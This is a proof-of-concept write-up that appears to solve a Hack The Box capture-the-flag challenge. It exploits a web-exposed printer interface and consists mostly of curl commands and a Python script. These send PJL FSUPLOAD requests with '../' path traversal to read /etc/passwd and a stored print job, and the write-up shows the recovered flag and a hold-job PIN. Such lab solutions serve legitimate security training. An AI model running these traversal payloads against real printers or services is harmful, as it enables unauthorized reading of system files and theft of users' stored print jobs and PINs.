# Wander :  Proof of Concept

## Target
`http://154.57.164.83:31236`

## Reproduction (curl)

```bash
BASE=http://154.57.164.83:31236

# 1. Confirm PJL execution
curl -s -X POST --data-urlencode 'pjl=@PJL INFO ID' "$BASE/printer" | grep -A1 '<p>'

# 2. Traverse and read the job file
curl -s -X POST --data-urlencode \
  'pjl=@PJL FSUPLOAD FORMAT:BINARY NAME="0:/../../home/default/readyjob" OFFSET=0 SIZE=1000' \
  "$BASE/printer" | sed -n 's/<br\/>/\n/gp'
```

Expected output contains:
```
@PJL COMMENT FLAG = "HTB{w4lk_4nd_w0nd3r}"
@PJL SET HOLDKEY="8214"
```

## Automated PoC (Python)

```python
import requests, re

BASE = "http://154.57.164.83:31236"
def send(pjl):
    r = requests.post(f"{BASE}/printer", data={"pjl": pjl})
    m = re.search(r"<p>(.*?)</p>", r.text, re.S)
    return m.group(1).replace("<br/>", "\n") if m else r.text

# arbitrary file read proof
print(send('@PJL FSUPLOAD FORMAT:BINARY NAME="0:/../../etc/passwd" OFFSET=0 SIZE=2000'))

# recover flag
out = send('@PJL FSUPLOAD FORMAT:BINARY NAME="0:/../../home/default/readyjob" OFFSET=0 SIZE=1000')
print(out)
for line in out.splitlines():
    if "FLAG" in line or "HOLDKEY" in line:
        print(">>", line)
```

## Result
- Flag: `HTB{w4lk_4nd_w0nd3r}`
- PIN (HOLDKEY): `8214`

## Safety
Read-only requests; no state modification performed.
